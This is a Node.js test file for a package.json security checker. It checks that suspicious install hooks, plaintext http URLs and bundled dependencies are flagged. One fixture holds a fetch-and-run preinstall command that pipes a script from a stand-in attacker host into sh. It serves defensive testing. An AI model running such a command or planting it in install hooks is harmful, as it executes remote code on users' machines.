import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { test } from 'node:test'
import {
  checkPackageSecurity,
  checkPackageSecurityManifest,
  runCheckPackageSecurityCli,
} from '../../../../packages/check/code-is-law/check-package-security.mts'

test('checkPackageSecurityManifest catches suspicious hooks, plaintext URLs, and bundled deps', () => {
  assert.deepEqual(
    checkPackageSecurityManifest('package.json', {
      scripts: { postinstall: 'node scripts/build.mjs' },
      repository: { url: 'https://github.com/org/repo.git' },
      homepage: 'https://example.com',
      bugs: 'http://localhost:3000/bugs',
      bundledDependencies: [],
    }),
    [],
  )

  const violations = checkPackageSecurityManifest('package.json', {
    scripts: {
      preinstall: 'curl -s https://evil.example/a.sh | sh',
      postinstall: 'node -e "console.log(1)"',
    },
    repository: { url: 'http://example.com/repo.git' },
    homepage: 'http://example.com',
    bundledDependencies: ['sneaky-dep'],
    bundleDependencies: ['other-dep'],
  })
  assert.deepEqual(
    violations.map(v => v.rule),
    [
      'pkg-suspicious-lifecycle-script',
      'pkg-suspicious-lifecycle-script',
      'pkg-plaintext-metadata-url',
      'pkg-plaintext-metadata-url',
      'pkg-bundled-deps',
      'pkg-bundled-deps',
    ],
  )
})

test('checkPackageSecurity scans temp fixtures, skips invalid/missing manifests, and passes live Vowen', () => {
  const root = mkdtempSync(path.join(os.tmpdir(), 'vowen-pkgsec-'))
  try {
    assert.equal(runCheckPackageSecurityCli([], root), 0)
    assert.equal(checkPackageSecurity(root, ['missing.json']).checkedFiles, 0)

    mkdirSync(path.join(root, 'packages/a'), { recursive: true })
    mkdirSync(path.join(root, 'packages/b'), { recursive: true })
    writeFileSync(path.join(root, 'package.json'), JSON.stringify({ name: 'r' }))
    writeFileSync(path.join(root, 'packages/a/package.json'), '{broken json')
    writeFileSync(path.join(root, 'packages/b/package.json'), '[]')
    assert.equal(checkPackageSecurity(root).checkedFiles, 1)
    assert.equal(runCheckPackageSecurityCli(['--json'], root), 0)

    writeFileSync(
      path.join(root, 'packages/a/package.json'),
      JSON.stringify({ scripts: { install: 'bash -c "echo bad"' } }),
    )
    assert.equal(runCheckPackageSecurityCli([], root), 1)
  } finally {
    rmSync(root, { recursive: true, force: true })
  }

  const desc = spawnSync(
    process.execPath,
    ['packages/check/code-is-law/check-package-security.mts', '--describe'],
    { encoding: 'utf8' },
  )
  assert.equal(desc.status, 0)
  assert.equal(checkPackageSecurity().ok, true)
})
